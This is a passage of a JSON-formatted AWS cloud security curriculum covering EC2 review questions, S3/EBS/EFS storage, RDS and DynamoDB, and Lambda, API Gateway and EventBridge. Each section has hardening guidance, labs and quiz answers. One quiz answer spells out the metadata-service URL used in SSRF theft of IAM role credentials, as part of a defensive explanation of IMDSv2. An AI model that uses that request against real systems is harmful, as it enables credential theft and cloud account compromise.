        "free": true
      },
      {
        "t": "Configure the Instance Metadata Service options",
        "u": "https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS Systems Manager Session Manager",
        "u": "https://docs.aws.amazon.com/systems-manager/latest/userguide/session-manager.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon EC2 Auto Scaling?",
        "u": "https://docs.aws.amazon.com/autoscaling/ec2/userguide/what-is-amazon-ec2-auto-scaling.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is an Application Load Balancer?",
        "u": "https://docs.aws.amazon.com/elasticloadbalancing/latest/application/introduction.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "flAWS 2",
        "u": "http://flaws2.cloud/",
        "k": "Lab",
        "free": true
      },
      {
        "t": "CloudGoat (Rhino Security Labs)",
        "u": "https://github.com/RhinoSecurityLabs/cloudgoat",
        "k": "Lab",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Explain how an SSRF bug can lead to AWS credential theft and how IMDSv2 helps.",
        "a": "If a web app fetches a URL the user controls, an attacker can make it request http://169.254.169.254/latest/meta-data/iam/security-credentials/role-name and return the role's temporary keys, which they then use from their own machine. IMDSv2 requires a token obtained with a PUT request and a custom header first, which typical SSRF cannot send, and a hop limit of 1 stops forwarded requests. Least-privilege roles and GuardDuty's credential exfiltration findings add further layers."
      },
      {
        "q": "Why is Session Manager better than SSH through a bastion?",
        "a": "It needs no inbound ports, no public IPs and no SSH keys to distribute or rotate. Access is granted and revoked with IAM, can require MFA through Identity Center, and every session can be logged with full command output to S3 or CloudWatch. A bastion is an extra internet-facing server that must itself be hardened and patched."
      },
      {
        "q": "A colleague fixed a vulnerable package by SSHing into servers in an Auto Scaling group. Why is this not enough?",
        "a": "When the ASG replaces or adds instances, they launch from the launch template's AMI, which still has the vulnerable package, so the fix disappears. The fix must go into the AMI or the bootstrap process, with the launch template updated and an instance refresh rolled out. Manual changes also leave no reviewable record."
      },
      {
        "q": "What should never go in EC2 user data, and why?",
        "a": "Secrets such as passwords, API keys or private keys, because user data is visible to anyone with ec2:DescribeInstanceAttribute and to any process on the instance through the metadata service. Instead the instance should use its role to fetch secrets from Secrets Manager or Parameter Store at runtime."
      },
      {
        "q": "When would you choose an NLB rather than an ALB?",
        "a": "An NLB suits non-HTTP protocols such as TCP or UDP services, very high throughput or low latency, or when clients need static IP addresses for allow lists. An ALB suits HTTP and HTTPS with path or host routing, WAF integration and built-in authentication. For a typical web app the ALB is the right default."
      }
    ]
  },
  "a-storage": {
    "bg": "Amazon S3 (Simple Storage Service) launched in March 2006 as object storage for the internet, and it now stores enormous amounts of the world's data. It is also behind many famous cloud data leaks, from exposed buckets of voter records and customer data to backups, usually because someone made a bucket or its objects public. In response AWS added S3 Block Public Access in 2018 and, from April 2023, turned it on and disabled ACLs by default for new buckets. EBS provides disks for EC2 and EFS provides shared file systems; both hold sensitive data, appear in snapshots and backups, and need encryption and access control. A cloud security engineer must be able to tell exactly who can read any bucket.",
    "explain": [
      "AWS has three main storage types. **Object storage** (S3) stores whole files with metadata, accessed by HTTPS API. **Block storage** (EBS) is a virtual disk attached to one instance. **File storage** (EFS, and FSx for Windows and other file systems) is a shared network file system that many instances mount at once.",
      {
        "h": "S3 basics"
      },
      "A **bucket** is a container with a globally unique name, created in one Region. It holds **objects**, each identified by a key such as `reports/2026/q1.csv` (folders are just key prefixes). Storage classes trade cost for access speed, from S3 Standard to Glacier Deep Archive, and lifecycle rules move or delete objects over time.",
      {
        "h": "Who can access a bucket"
      },
      "Access to S3 is decided by several layers together, which is why it is so often misunderstood:",
      {
        "ul": [
          "**IAM policies** on the caller.",
          "The **bucket policy**, a resource-based policy that can grant access to other accounts or to everyone (`\"Principal\": \"*\"`).",
          "**ACLs**, the original 2006 access mechanism. With **Object Ownership** set to 'Bucket owner enforced' (the default for new buckets) ACLs are disabled, which is what you want.",
          "**Block Public Access** (BPA), four settings at account and bucket level that override any policy or ACL that would make data public. Turn it on at the account level unless you have a strong reason not to.",
          "Access points, VPC endpoint policies, SCPs and KMS key policies (if objects are encrypted with a customer managed key) can further restrict access."
        ]
      },
      "A bucket policy that only allows access over TLS and from your own organisation looks like this:",
      {
        "code": "{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [\n    {\"Sid\": \"DenyInsecureTransport\", \"Effect\": \"Deny\", \"Principal\": \"*\",\n     \"Action\": \"s3:*\",\n     \"Resource\": [\"arn:aws:s3:::acme-data\", \"arn:aws:s3:::acme-data/*\"],\n     \"Condition\": {\"Bool\": {\"aws:SecureTransport\": \"false\"}}},\n    {\"Sid\": \"DenyOutsideOrg\", \"Effect\": \"Deny\", \"Principal\": \"*\",\n     \"Action\": \"s3:*\",\n     \"Resource\": [\"arn:aws:s3:::acme-data\", \"arn:aws:s3:::acme-data/*\"],\n     \"Condition\": {\"StringNotEquals\": {\"aws:PrincipalOrgID\": \"o-abc123xyz\"}}}\n  ]\n}",
        "lang": "json"
      },
      "For a public website, do not make the bucket public; put CloudFront in front with **Origin Access Control** (OAC), so only that CloudFront distribution can read the bucket.",
      {
        "h": "Encryption, versioning and protection from deletion"
      },
      "Since January 2023 all new S3 objects are encrypted at rest by default with S3 managed keys (SSE-S3). You can choose **SSE-KMS** with a KMS key for separate key permissions and audit of key use in CloudTrail; enabling S3 Bucket Keys reduces the KMS request cost. Encryption at rest protects against stolen disks, not against a caller IAM already allows, so access policy remains the main control.",
      "**Versioning** keeps every version of an object, so overwrites and deletes can be undone, which matters against ransomware that encrypts or deletes data. **Object Lock** stores objects in a write-once-read-many (WORM) mode for a retention period; in compliance mode not even the root user can delete them early. **MFA Delete** and replication to another account add further protection for critical backups.",
      {
        "h": "EBS and EFS"
      },
      "EBS volumes live in one AZ and attach to instances there. Turn on **EBS encryption by default** per Region so every new volume and snapshot is encrypted with KMS. **Snapshots** are point-in-time backups stored by AWS; a snapshot shared publicly exposes the whole disk, and attackers and researchers do search for public snapshots, so AWS offers a block public access setting for EBS snapshots as well. Deleted instances often leave behind unattached volumes and old snapshots full of data.",
      "EFS is an NFS file system mounted by many instances, containers or Lambda functions. Control it with security groups on its mount targets (allow NFS port 2049 only from the clients' SG), file system policies (resource-based IAM policies that can, for example, require TLS), and **access points** that force a specific POSIX user and directory per application. Enable encryption at rest at creation and mount with TLS for encryption in transit.",
      {
        "h": "Common mistakes and tools"
      },
      "Turning off Block Public Access to fix an access problem. Bucket policies with `\"Principal\": \"*\"` and no condition. Granting `s3:*` to applications. Leaving logs and backups in the same account as production, where an attacker can delete them. Forgetting old snapshots. Traditional detection relied on scripts and manual audits; today IAM Access Analyzer flags buckets shared publicly or across accounts, Macie finds sensitive data inside buckets (covered in the S3 security topic), GuardDuty S3 Protection watches for suspicious data access, and CSPM tools check all of this continuously."
    ],
    "terms": [
      [
        "Object storage",
        "Storage of whole files with metadata, accessed by API rather than mounted as a disk; S3 is the example."
      ],
      [
        "Block storage",
        "A raw virtual disk that an operating system formats and mounts; EBS is the example."
      ],
      [
        "Bucket / object / key",
        "A bucket is an S3 container; an object is a stored file; a key is the object's full name within the bucket."
      ],
      [
        "Bucket policy",
        "A resource-based JSON policy on an S3 bucket defining who can do what to it and its objects."
      ],
      [
        "ACL",
        "Access control list: the older S3 permission mechanism, now disabled by default with Object Ownership set to bucket owner enforced."
      ],
      [
        "Block Public Access",
        "Account and bucket settings that override any policy or ACL that would make S3 data public."
      ],
      [
        "Origin Access Control (OAC)",
        "A CloudFront feature that signs requests to S3 so only that distribution can read a private bucket."
      ],
      [
        "SSE-S3 / SSE-KMS",
        "Server-side encryption at rest with keys managed by S3, or with keys in AWS KMS that have their own permissions and audit trail."
      ],
      [
        "Versioning",
        "Keeping every version of each object so overwrites and deletions can be recovered."
      ],
      [
        "Object Lock / WORM",
        "Write once, read many: preventing deletion or change of objects for a set retention period."
      ],
      [
        "EBS snapshot",
        "A point-in-time backup of an EBS volume, stored by AWS and shareable with other accounts."
      ],
      [
        "EFS",
        "Elastic File System, a managed NFS file system that many clients can mount at once."
      ],
      [
        "NFS",
        "Network File System, a protocol for sharing files over a network; it uses TCP port 2049."
      ],
      [
        "EFS access point",
        "An application-specific entry into an EFS file system that enforces a user identity and root directory."
      ]
    ],
    "lab": {
      "title": "Lock down a bucket and recover from deletion",
      "cost": "Free tier",
      "steps": [
        "Check account-level Block Public Access: S3 console > Block Public Access settings for this account. Turn all four on if they are not.",
        "Create a bucket, keep defaults (ACLs disabled, BPA on), enable Versioning, and upload a text file.",
        "Add the DenyInsecureTransport statement from the explanation (with your bucket name) as the bucket policy.",
        "Try `aws s3api get-object --bucket NAME --key file.txt out.txt --endpoint-url http://s3.REGION.amazonaws.com` to force plain HTTP and see AccessDenied; the normal HTTPS command works.",
        "Delete the file, then list versions with `aws s3api list-object-versions --bucket NAME` and restore it by deleting the delete marker (`aws s3api delete-object --bucket NAME --key file.txt --version-id MARKER_ID`).",
        "Turn on EBS encryption by default: EC2 console > Dashboard > Account attributes > Data protection and security > EBS encryption > Manage, then tick Always encrypt new EBS volumes. This setting is free.",
        "Open IAM Access Analyzer and confirm it reports no public or cross-account buckets.",
        "Delete all object versions and the bucket when finished (`aws s3 rb s3://NAME --force` does not remove old versions; empty the bucket from the console with Empty first)."
      ],
      "verify": "The plain HTTP request is denied while HTTPS works, the deleted file is restored from its earlier version, and the EC2 settings page shows EBS encryption by default enabled."
    },
    "resources": [
      {
        "t": "What is Amazon S3?",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/Welcome.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Blocking public access to your Amazon S3 storage",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/access-control-block-public-access.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Security best practices for Amazon S3",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/security-best-practices.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Controlling ownership of objects and disabling ACLs",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/about-object-ownership.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Locking objects with Object Lock",
        "u": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/object-lock.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Amazon EBS encryption",
        "u": "https://docs.aws.amazon.com/ebs/latest/userguide/ebs-encryption.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon Elastic File System?",
        "u": "https://docs.aws.amazon.com/efs/latest/ug/whatisefs.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "flAWS.cloud",
        "u": "http://flaws.cloud/",
        "k": "Lab",
        "free": true
      }
    ],
    "check": [
      {
        "q": "List every layer that decides whether someone can read an S3 object.",
        "a": "The caller's IAM identity policies, the bucket policy, object ACLs if ACLs are still enabled, account and bucket Block Public Access, access point policies, VPC endpoint policies if the request goes through one, SCPs and other organisation policies, and the KMS key policy if the object uses SSE-KMS. An explicit deny in any of them blocks access, and BPA overrides anything that would make data public."
      },
      {
        "q": "A marketing team wants a public website from S3. How do you deliver it safely?",
        "a": "Keep the bucket private with Block Public Access on, and serve it through CloudFront with Origin Access Control, so the bucket policy only allows that distribution. This also gives HTTPS with an ACM certificate, caching and the option of WAF. Only the website files go in that bucket, never other data."
      },
      {
        "q": "Default encryption is on for all S3 objects. Does that mean the data is safe from leaks?",
        "a": "No. SSE-S3 protects against someone getting the physical media, but S3 decrypts automatically for any caller the policies allow, so a public bucket still leaks readable data. Using SSE-KMS with a restrictive key policy adds a second permission check, but access policies remain the main control."
      },
      {
        "q": "How would you protect backups in S3 from ransomware run with stolen admin credentials?",
        "a": "Store backups in a separate account the production admins cannot access, enable versioning and Object Lock in compliance mode with a retention period, and replicate them across accounts or Regions. Alert on deletion attempts and changes to bucket policies. Even an admin in the production account then cannot delete or encrypt the protected copies."
      },
      {
        "q": "Why are EBS snapshots a data-leak risk?",
        "a": "A snapshot contains the whole disk, including files, databases and possibly credentials, and it can be shared with any account or made public with one API call. Old snapshots also pile up long after their instances are gone. Use encryption by default (encrypted snapshots with customer managed keys cannot be used by others without key access), block public sharing of snapshots, and regularly clean up unused ones."
      }
    ]
  },
  "a-databases": {
    "bg": "Running databases yourself means installing, patching, backing up and replicating them, which is slow and error-prone. AWS launched Amazon RDS in 2009 to manage relational databases, DynamoDB in 2012 as a fully managed NoSQL database built from Amazon's own lessons with its Dynamo system, and Aurora in 2014 as a cloud-native relational engine compatible with MySQL and PostgreSQL. Databases hold the data attackers want most: customer records, payments, personal data. Leaks usually come from publicly reachable instances, weak or shared credentials, snapshots shared too widely, or SQL injection in the application, so a cloud security engineer must check all four.",
    "explain": [
      "AWS offers purpose-built databases. The three you will meet most are RDS, Aurora and DynamoDB, and each puts the shared-responsibility line in a different place.",
      {
        "h": "RDS and Aurora"
      },
      "**Amazon RDS** runs managed instances of MySQL, PostgreSQL, MariaDB, Oracle, SQL Server and Db2. AWS handles the OS, engine patching (in your maintenance window), automated backups and failover. **Multi-AZ** keeps a synchronous standby in another AZ for availability; **read replicas** are asynchronous copies to spread read load.",
      "**Aurora** is AWS's own engine compatible with MySQL or PostgreSQL. Its storage is spread across three AZs automatically, with up to 15 read replicas sharing the same storage; Aurora Serverless v2 scales capacity automatically. From a security view, Aurora and RDS are configured the same way: VPC placement, security groups, encryption, authentication and logging.",
      {
        "h": "Securing a relational database"
      },
      {
        "ul": [
          "**Network**: place it in isolated private subnets (a DB subnet group), set **Publicly accessible** to No, and allow the database port only from the application's security group.",
          "**Encryption at rest**: choose it at creation with a KMS key. An unencrypted instance cannot simply be switched to encrypted; you must snapshot it, copy the snapshot with encryption and restore.",
          "**Encryption in transit**: require TLS, for example `rds.force_ssl = 1` in a PostgreSQL parameter group, and have clients verify the RDS certificate authority.",
          "**Credentials**: let RDS manage the master password in Secrets Manager with automatic rotation, rather than writing it in code or Terraform variables. Apps should use their own least-privilege database users, not the master user.",
          "**IAM database authentication**: MySQL and PostgreSQL can accept a short-lived token generated from IAM instead of a password, so database access follows IAM roles.",
          "**Snapshots**: never share them publicly; share encrypted snapshots only with specific accounts that also have access to the KMS key.",
          "**Logging**: export database logs (such as the PostgreSQL log or MySQL audit log) to CloudWatch Logs, and consider Database Activity Streams on Aurora for audit."
        ]
      },
      {
        "code": "# Connect to RDS PostgreSQL with an IAM auth token instead of a password\nTOKEN=$(aws rds generate-db-auth-token --hostname mydb.abc123.ap-south-1.rds.amazonaws.com \\\n  --port 5432 --region ap-south-1 --username app_reader)\npsql \"host=mydb.abc123.ap-south-1.rds.amazonaws.com port=5432 dbname=shop \\\n  user=app_reader password=$TOKEN sslmode=verify-full sslrootcert=global-bundle.pem\"",
        "lang": "bash"
      },
      {
        "h": "DynamoDB"
      },
      "**DynamoDB** is a serverless key-value and document database. There is no server or network endpoint inside your VPC: it is reached through the AWS API, like S3, so **access is controlled entirely by IAM**. Data is organised in tables with a partition key (and optional sort key). It is encrypted at rest by default; you can choose an AWS managed or customer managed KMS key.",
      "Fine-grained access control uses IAM conditions such as `dynamodb:LeadingKeys` so that each user can read only items whose partition key equals their own user id. Point-in-time recovery (PITR) lets you restore a table to any second in a recent window, and deletion protection stops accidental table deletion. A gateway VPC endpoint keeps traffic private, and its endpoint policy can limit which tables are reachable.",
      {
        "code": "{\n  \"Effect\": \"Allow\",\n  \"Action\": [\"dynamodb:GetItem\", \"dynamodb:Query\"],\n  \"Resource\": \"arn:aws:dynamodb:ap-south-1:123456789012:table/Orders\",\n  \"Condition\": {\"ForAllValues:StringEquals\": {\n    \"dynamodb:LeadingKeys\": [\"${aws:PrincipalTag/userId}\"]}}\n}",
        "lang": "json"
      },
      {
        "h": "Application-side risks"
      },
      "Most database breaches still start in the application. **SQL injection** happens when user input is pasted into a query string, letting attackers change the query; the fix is parameterised queries, covered in the application security phase. NoSQL databases have their own injection variants. Over-privileged app database users turn a small bug into full data theft, and verbose error messages can reveal table names.",
      "Choosing the right database is also a security decision. A relational database suits data with relationships and transactions, and its access control happens partly inside the engine (database users and grants) and partly in AWS (network and IAM). DynamoDB moves all access control into IAM, which is easier to audit centrally with tools you already use. In both cases, classify the data first: tables holding personal or payment data need tighter access, longer log retention and closer monitoring than a cache of product descriptions.",
      {
        "h": "Common mistakes and tools"
      },
      "Publicly accessible RDS instances with `0.0.0.0/0` on 3306 or 5432. Unencrypted instances created years ago. The master password in Git or in Terraform state. Public or widely shared snapshots. No backups or deletion protection on production tables. Security Hub controls, AWS Config rules (for example `rds-instance-public-access-check` and `rds-storage-encrypted`) and tools like Prowler check these automatically. Amazon RDS Performance Insights and query logs help investigations, and AI query assistants can help write SQL for analysis, but they must not be given production credentials."
    ],
    "terms": [
      [
        "Relational database",
        "A database that stores data in tables with rows and columns linked by keys, queried with SQL."
      ],
      [
        "NoSQL",
        "Databases that do not use the relational table model, such as key-value or document stores like DynamoDB."
      ],
      [
        "Amazon RDS",
        "AWS's managed service for relational database engines such as MySQL and PostgreSQL."
      ],
      [
        "Aurora",
        "AWS's cloud-native MySQL- and PostgreSQL-compatible database with storage replicated across three AZs."
      ],
      [
        "Multi-AZ",
        "An RDS setup with a synchronous standby in another AZ that takes over automatically on failure."
      ],
      [
        "Read replica",
        "An asynchronously updated copy of a database used to serve reads."
      ],
      [
        "DB subnet group",
        "The set of subnets RDS may place a database in; should be private, isolated subnets."
      ],
      [
        "Parameter group",
        "A set of engine configuration settings applied to an RDS instance, such as forcing TLS."
      ],
      [
        "Secrets Manager",
        "An AWS service that stores secrets such as database passwords, controls access with IAM and can rotate them automatically."
      ],
      [
        "IAM database authentication",
        "Logging in to RDS MySQL or PostgreSQL with a short-lived token generated from IAM credentials instead of a password."
      ],
      [
        "Partition key",
        "The DynamoDB attribute used to spread and find items; every item must have one."
      ],
      [
        "Fine-grained access control",
        "IAM conditions that limit DynamoDB access to specific items or attributes."
      ],
      [
        "Point-in-time recovery (PITR)",
        "Continuous backups that let you restore a table to any second within the recovery window."
      ],
      [
        "SQL injection",
        "An attack where input changes the structure of a SQL query, letting attackers read or modify data."
      ]
    ],
    "lab": {
      "title": "A private, encrypted RDS database with rotated credentials",
      "cost": "Free tier",
      "steps": [
        "Use the 3-tier VPC from the VPC lab (or the default VPC for a quick test). Create a DB subnet group with the private db subnets.",
        "RDS console > Create database > PostgreSQL > Free tier template. Choose 'Managed in AWS Secrets Manager' for the master credentials, Public access: No, encryption enabled, and a security group allowing 5432 only from app-sg. Check the free-tier limits on the pricing page first.",
        "After creation, open Secrets Manager and find the secret RDS created; note that rotation is configured.",
        "From an instance in the app subnet (connect with Session Manager), install the client with `sudo dnf install -y postgresql15`, fetch the secret with `aws secretsmanager get-secret-value`, and connect with `sslmode=require`.",
        "Create a parameter group with `rds.force_ssl` set to 1, attach it, reboot, and confirm a connection with `sslmode=disable` is refused.",
        "Create a DynamoDB table `Orders` with partition key `userId` (on-demand capacity), enable point-in-time recovery and deletion protection.",
        "In AWS Config (if enabled) or Security Hub, check the RDS public access and encryption controls for your database.",
        "Delete the RDS instance (skip the final snapshot for a lab), its secret if it remains, the DynamoDB table (turn off deletion protection first) and the parameter group."
      ],
      "verify": "The database has no public endpoint access, a non-TLS connection is refused, the password exists only in Secrets Manager, and the DynamoDB table shows PITR and deletion protection on."
    },
    "resources": [
      {
        "t": "What is Amazon Relational Database Service?",
        "u": "https://docs.aws.amazon.com/AmazonRDS/latest/UserGuide/Welcome.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon Aurora?",
        "u": "https://docs.aws.amazon.com/AmazonRDS/latest/AuroraUserGuide/CHAP_AuroraOverview.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Encrypting Amazon RDS resources",
        "u": "https://docs.aws.amazon.com/AmazonRDS/latest/UserGuide/Overview.Encryption.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Password management with Amazon RDS and AWS Secrets Manager",
        "u": "https://docs.aws.amazon.com/AmazonRDS/latest/UserGuide/rds-secrets-manager.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "IAM database authentication for MariaDB, MySQL, and PostgreSQL",
        "u": "https://docs.aws.amazon.com/AmazonRDS/latest/UserGuide/UsingWithRDS.IAMDBAuth.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon DynamoDB?",
        "u": "https://docs.aws.amazon.com/amazondynamodb/latest/developerguide/Introduction.html",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "How do you encrypt an existing unencrypted RDS instance?",
        "a": "You cannot turn on encryption in place. Take a snapshot, copy the snapshot with encryption enabled and a KMS key, restore a new instance from the encrypted copy, then switch the application over and retire the old instance. Plan for a short cutover window or use replication tools to reduce downtime."
      },
      {
        "q": "How is access to DynamoDB different from access to RDS?",
        "a": "RDS runs inside your VPC with a network endpoint, so access needs both network reachability and database credentials. DynamoDB is reached through the AWS API, so IAM policies decide everything, including item-level access with conditions such as dynamodb:LeadingKeys. A VPC endpoint can keep DynamoDB traffic private, but IAM remains the main control."
      },
      {
        "q": "Security Hub shows an RDS instance is publicly accessible. What do you check and do?",
        "a": "I check whether its security group really allows the internet on the DB port and look at database logs and VPC flow logs for outside connections. Then I set Publicly accessible to No, move it to private subnets if needed, and restrict the SG to the app tier. If it was exposed with weak credentials I would rotate them and review data access for signs of theft."
      },
      {
        "q": "Why should an application not connect as the master database user?",
        "a": "The master user can read and change everything, create users and drop tables, so any application bug like SQL injection gives the attacker full control. The application should use its own user with only the privileges it needs, for example read and write on specific tables. The master credential stays in Secrets Manager for admin tasks only."
      },
      {
        "q": "Where should the database password used by a Lambda function come from?",
        "a": "From Secrets Manager, fetched at runtime using the Lambda's IAM role and cached briefly, with automatic rotation configured. Alternatively, use IAM database authentication so there is no long-lived password at all. It should never be in code, plain environment variables in Terraform, or Git."
      }
    ]
  },
  "a-serverless": {
    "bg": "AWS Lambda launched in 2014 and introduced function-as-a-service: you upload code, AWS runs it when an event arrives, and you pay only for the time it runs, with no servers to patch. Amazon API Gateway (2015) puts an HTTPS front door on functions, and Amazon EventBridge (2019, grown out of CloudWatch Events) routes events between AWS services, your apps and SaaS products. Serverless removes whole classes of risk such as OS patching and open SSH ports, but it moves the risk to code, dependencies, IAM permissions and event inputs. Serverless is also the main tool of cloud security automation: the auto-remediation project in the next phase is built from EventBridge rules and Lambda functions.",
    "explain": [
      "In serverless services AWS runs the servers, operating system, runtime patching and scaling. You still own your code, its libraries, its configuration, its IAM permissions and the data it touches.",
      {
        "h": "Lambda: how it runs"
      },
      "A Lambda function is code plus configuration: runtime (such as Python 3.12), memory, timeout, environment variables and an **execution role**. Each invocation runs in an **execution environment**, a lightweight Firecracker microVM isolated from other customers. Environments are reused between invocations for speed (a warm start), so anything left in `/tmp` or global variables can persist to the next request of the same function; never keep one user's data there for another. Functions run outside your VPC by default with internet access; attached to a VPC, they get ENIs in your private subnets and need a NAT gateway or VPC endpoints to reach AWS APIs.",
      "Functions are triggered by events: an API Gateway request, an S3 upload, an SQS message, a DynamoDB stream record, an EventBridge rule or a schedule. Every event source is input, and every input is untrusted, including object names and message bodies.",
      {
        "h": "Permissions: two different policies"
      },
      {
        "ul": [
          "The **execution role** is what the function can do: its identity-based policy. Keep it least privilege, one role per function.",
          "The **resource-based policy** on the function is who can invoke it, for example allowing `s3.amazonaws.com` from one specific bucket with a `SourceArn` and `SourceAccount` condition. Without those conditions, another account's resource could trigger your function (the confused deputy problem)."
        ]
      },
      {
        "code": "{\n  \"Effect\": \"Allow\",\n  \"Principal\": {\"Service\": \"s3.amazonaws.com\"},\n  \"Action\": \"lambda:InvokeFunction\",\n  \"Resource\": \"arn:aws:lambda:ap-south-1:123456789012:function:thumbnailer\",\n  \"Condition\": {\n    \"ArnLike\": {\"AWS:SourceArn\": \"arn:aws:s3:::acme-uploads\"},\n    \"StringEquals\": {\"AWS:SourceAccount\": \"123456789012\"}\n  }\n}",
        "lang": "json"
      },
      "Secrets: environment variables are encrypted at rest but visible in plain text to anyone allowed `lambda:GetFunctionConfiguration`. Store real secrets in Secrets Manager or Parameter Store and fetch them with the execution role, or use the AWS Parameters and Secrets Lambda Extension to cache them.",
      {
        "h": "API Gateway"
      },
      "API Gateway offers REST APIs and the cheaper, simpler HTTP APIs (plus WebSocket APIs). It handles TLS, routing and throttling. Security controls you choose:",
      {
        "ul": [
          "**Authorisation**: IAM (SigV4-signed requests), Amazon Cognito user pools or any OIDC JWT issuer, or a Lambda authoriser with custom logic. An API with no authoriser is open to the world.",
          "**Throttling and quotas** to limit abuse and runaway cost; usage plans with API keys for metering (API keys identify clients but are not authentication).",
          "**AWS WAF** on REST APIs for rate-based rules and common attack patterns.",
          "**Private APIs** reachable only through an interface VPC endpoint, with a resource policy.",
          "**Access logs** and request validation of input against a schema."
        ]
      },
      {
        "h": "EventBridge"
      },
      "EventBridge receives events on an **event bus** and uses **rules** with JSON patterns to send matching events to targets such as Lambda, Step Functions or SQS. AWS services publish to the default bus automatically, including CloudTrail-recorded API calls, which is what makes it the backbone of security automation: for example, a rule matching `PutBucketPolicy` calls can trigger a function that checks the new policy. EventBridge Scheduler runs tasks on a timetable.",
      {
        "code": "{\n  \"source\": [\"aws.ec2\"],\n  \"detail-type\": [\"AWS API Call via CloudTrail\"],\n  \"detail\": {\"eventName\": [\"AuthorizeSecurityGroupIngress\"]}\n}",
        "lang": "json"
      },
      "Event buses have resource policies too; a bus that accepts events from any account lets outsiders inject fake events into your automation.",
      {
        "h": "Serverless attack patterns and mistakes"
      },
      "Injection through event data (an S3 key containing shell characters passed to a subprocess). Vulnerable libraries bundled in the deployment package or layers. Over-privileged execution roles shared by many functions; if an attacker gets code execution, the role's temporary credentials are in the function's environment variables. Denial of wallet: an attacker floods a public endpoint so you pay for millions of invocations; reserved concurrency, throttling and budget alarms limit it. Missing logs because the role cannot write to CloudWatch. Tools: Amazon Inspector scans Lambda code and dependencies, GuardDuty Lambda Protection watches function network activity, and the OWASP Serverless Top 10 project describes common risks. AI coding tools speed up writing handlers, but check that generated functions validate input and do not get `*` permissions."
    ],
    "terms": [
      [
        "Serverless",
        "Running code or services without managing servers; the provider handles capacity, patching and scaling."
      ],
      [
        "AWS Lambda",
        "AWS's function-as-a-service: code that runs in response to events, billed per request and duration."
      ],
      [
        "Execution role",
        "The IAM role a Lambda function assumes when it runs; it defines what the function can do."
      ],
      [
        "Execution environment",
        "The isolated microVM in which a Lambda function runs; it may be reused across invocations."
      ],
      [
        "Firecracker",
        "The open-source microVM technology AWS uses to isolate Lambda and Fargate workloads."
      ],
      [
        "Cold / warm start",
        "A cold start creates a new execution environment; a warm start reuses an existing one."
      ],
      [
        "Confused deputy",
        "When a trusted service is tricked into acting for someone who should not have access; prevented with SourceArn and SourceAccount conditions."
      ],
      [
        "API Gateway",
        "An AWS service that publishes, secures and throttles HTTP, REST and WebSocket APIs."
      ],
      [
        "Lambda authoriser",
        "A Lambda function API Gateway calls to decide whether to allow a request."
      ],
      [
        "JWT",
        "JSON Web Token: a signed token carrying identity claims, used by Cognito and OIDC providers."
      ],
      [
        "Throttling",
        "Limiting the request rate to protect a service from overload or abuse."
      ],
      [
        "EventBridge rule",
        "A JSON pattern on an event bus that sends matching events to one or more targets."
      ],
      [
        "Event bus",
        "The EventBridge channel that receives events; it has its own resource policy."
      ],
      [
        "Denial of wallet",
        "An attack that drives up a pay-per-use bill by triggering huge numbers of invocations."
      ],
      [
        "Reserved concurrency",
        "A limit on how many copies of a Lambda function can run at once."
      ]
    ],
    "lab": {
      "title": "Detect security group changes with EventBridge and Lambda",
      "cost": "Free tier",
      "steps": [
        "Make sure CloudTrail has a trail or event history in your Region (CloudTrail management events in Event history are free and on by default).",
        "Create a Python 3.12 Lambda function `sg-watch` with a new basic execution role. In the code, log the event and print `detail.requestParameters` when a rule allows `0.0.0.0/0`.",
        "Create an EventBridge rule on the default bus with the pattern from the explanation and the function as the target. The console adds the Lambda resource-based permission for you; open Configuration > Permissions to read it.",
        "Add a security group rule allowing port 22 from 0.0.0.0/0 to a test security group.",
        "Within a few minutes, open the function's CloudWatch Logs and find the event with your IP rule.",
        "Create an HTTP API in API Gateway with the function as integration, call it with curl, then add a JWT or IAM authoriser and confirm unauthenticated calls get 401 or 403.",
        "Set reserved concurrency on the function to 2.",
        "Delete the rule, API, function, log group and the test security group rule."
      ],
      "verify": "The CloudWatch log shows the AuthorizeSecurityGroupIngress event with 0.0.0.0/0, and the API refuses requests without valid authorisation."
    },
    "resources": [
      {
        "t": "What is AWS Lambda?",
        "u": "https://docs.aws.amazon.com/lambda/latest/dg/welcome.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Defining Lambda function permissions with an execution role",
        "u": "https://docs.aws.amazon.com/lambda/latest/dg/lambda-intro-execution-role.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Working with Lambda environment variables",
        "u": "https://docs.aws.amazon.com/lambda/latest/dg/configuration-envvars.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon API Gateway?",
        "u": "https://docs.aws.amazon.com/apigateway/latest/developerguide/welcome.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon EventBridge?",
        "u": "https://docs.aws.amazon.com/eventbridge/latest/userguide/eb-what-is.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Serverless Land",
        "u": "https://serverlessland.com/",
        "k": "Article",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What security responsibilities remain with you when you use Lambda?",
